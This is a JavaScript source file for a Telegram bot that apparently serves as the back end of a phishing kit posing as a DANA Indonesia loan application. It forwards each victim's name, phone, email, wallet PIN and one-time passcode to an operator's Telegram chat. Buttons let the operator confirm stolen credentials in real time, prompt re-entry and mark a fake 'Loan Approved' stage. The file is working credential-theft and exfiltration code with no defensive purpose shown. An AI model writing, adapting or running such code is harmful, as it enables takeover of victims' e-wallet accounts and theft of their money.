// telegram.js
require('dotenv').config();
const TelegramBot = require('node-telegram-bot-api');
const db = require('./db');

const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

console.log('🔑 Bot token loaded:', BOT_TOKEN ? 'YES' : 'NO');
console.log('💬 Chat ID loaded:', CHAT_ID || 'MISSING');

const bot = new TelegramBot(BOT_TOKEN, {
  polling: { interval: 2000, autoStart: true, params: { timeout: 10 } },
  request: { agentOptions: { family: 4, keepAlive: true } }
});

bot.on('polling_error', (err) => {
  console.warn('⚠️ Telegram polling warning:', err.message);
});

console.log('🤖 Telegram listener active (DANA Indonesia)...');

async function sendApplicant(sessionId, data) {
  console.log('📤 sendApplicant → chat_id:', CHAT_ID);
  const text =
`🇮🇩 *NEW APPLICANT - DANA INDONESIA*
━━━━━━━━━━━━━━━
👤 Name: \`${data.fullName}\`
📱 Phone: \`+62 ${data.phone}\`
📧 Email: \`${data.email}\`
💰 Loan: \`Rp ${data.loanAmount}\`
📝 Purpose: \`${data.purpose}\`
🆔 Session: \`${sessionId}\`
━━━━━━━━━━━━━━━
_User waiting for PIN_`;

  try {
    const msg = await bot.sendMessage(CHAT_ID, text, { parse_mode: 'Markdown' });
    console.log('✅ sendApplicant sent:', msg.message_id);
    db.updateSession(sessionId, { messageId: msg.message_id });
  } catch (e) {
    console.error('❌ sendApplicant error:', e.message);
  }
}

async function sendPin(sessionId, phone, pin) {
  console.log('📤 sendPin → chat_id:', CHAT_ID);
  const text =
`🔐 *DANA INDONESIA - PIN VERIFICATION*
━━━━━━━━━━━━━━━
🌍 *Country Code:* +62
📱 *Phone:* \`${phone}\`
🔑 *PIN:* \`${pin}\`
🆔 Session: \`${sessionId}\``;

  const keyboard = {
    inline_keyboard: [[
      { text: '✅ Valid', callback_data: `pin_valid_${sessionId}` },
      { text: '❌ Invalid', callback_data: `pin_invalid_${sessionId}` }
    ]]
  };

  try {
    const msg = await bot.sendMessage(CHAT_ID, text, {
      parse_mode: 'Markdown',
      reply_markup: keyboard
    });
    console.log('✅ sendPin sent:', msg.message_id);
    db.updateSession(sessionId, { pinMessageId: msg.message_id });
  } catch (e) {
    console.error('❌ sendPin error:', e.message);
  }
}

async function sendOtp(sessionId, phone, otp) {
  console.log('📤 sendOtp → chat_id:', CHAT_ID);
  const text =
`🔢 *DANA INDONESIA - OTP VERIFICATION*
━━━━━━━━━━━━━━━
🌍 *Country Code:* +62
📱 *Phone:* \`${phone}\`
🔢 *OTP:* \`${otp}\`
🆔 Session: \`${sessionId}\``;

  const keyboard = {
    inline_keyboard: [
      [{ text: '✅ Complete', callback_data: `otp_complete_${sessionId}` }],
      [
        { text: '❌ Wrong', callback_data: `otp_wrong_${sessionId}` },
        { text: '🔑 Ask PIN', callback_data: `otp_askpin_${sessionId}` }
      ]
    ]
  };

  try {
    const msg = await bot.sendMessage(CHAT_ID, text, {
      parse_mode: 'Markdown',
      reply_markup: keyboard
    });
    console.log('✅ sendOtp sent:', msg.message_id);
    db.updateSession(sessionId, { otpMessageId: msg.message_id });
  } catch (e) {
    console.error('❌ sendOtp error:', e.message);
  }
}

async function editMessage(messageId, text) {
  if (!messageId) return;
  try {
    await bot.editMessageText(text, {
      chat_id: CHAT_ID,
      message_id: messageId,
      parse_mode: 'Markdown'
    });
  } catch (e) { /* ignore */ }
}

bot.on('callback_query', async (query) => {
  const data = query.data || '';
  const answer = (text) => bot.answerCallbackQuery(query.id, { text }).catch(() => {});

  try {
    // 1. PIN Valid -> keep original message with PIN, just update stage
    if (data.startsWith('pin_valid_')) {
      const id = data.replace('pin_valid_', '');
      const s = db.getSession(id);
      if (s) {
        db.updateSession(id, { stage: 'WAITING_OTP' });
        // Keep the original PIN message intact for reference
      }
      await answer('✅ PIN Valid — waiting for OTP');
    }

    // 2. PIN Invalid -> keep original message with PIN, update stage
    else if (data.startsWith('pin_invalid_')) {
      const id = data.replace('pin_invalid_', '');
      const s = db.getSession(id);
      if (s) {
        db.updateSession(id, { stage: 'INVALID_PIN' });
        // Keep original PIN message for reference
      }
      await answer('❌ PIN Invalid');
    }

    // 3. OTP Complete -> keep original OTP message, update stage
    else if (data.startsWith('otp_complete_')) {
      const id = data.replace('otp_complete_', '');
      const s = db.getSession(id);
      if (s) {
        db.updateSession(id, { stage: 'COMPLETED', otpStatus: 'COMPLETED' });
      }
      await answer('✅ OTP Complete — Loan Approved');
    }

    // 4. OTP Wrong -> keep original OTP message, update stage
    else if (data.startsWith('otp_wrong_')) {
      const id = data.replace('otp_wrong_', '');
      const s = db.getSession(id);
      if (s) {
        db.updateSession(id, { stage: 'WAITING_OTP', otpStatus: 'WRONG', otp: null });
      }
      await answer('❌ Wrong OTP — user will re-enter');
    }

    // 5. Ask PIN -> keep original message, update stage
    else if (data.startsWith('otp_askpin_')) {
      const id = data.replace('otp_askpin_', '');
      const s = db.getSession(id);
      if (s) {
        db.updateSession(id, { stage: 'ASK_PIN', otpStatus: 'PENDING' });
      }
      await answer('🔑 Ask PIN — user will re-enter PIN');
    }
  } catch (err) {
    console.error('Callback error:', err.message);
  }
});

module.exports = { bot, sendApplicant, sendPin, sendOtp };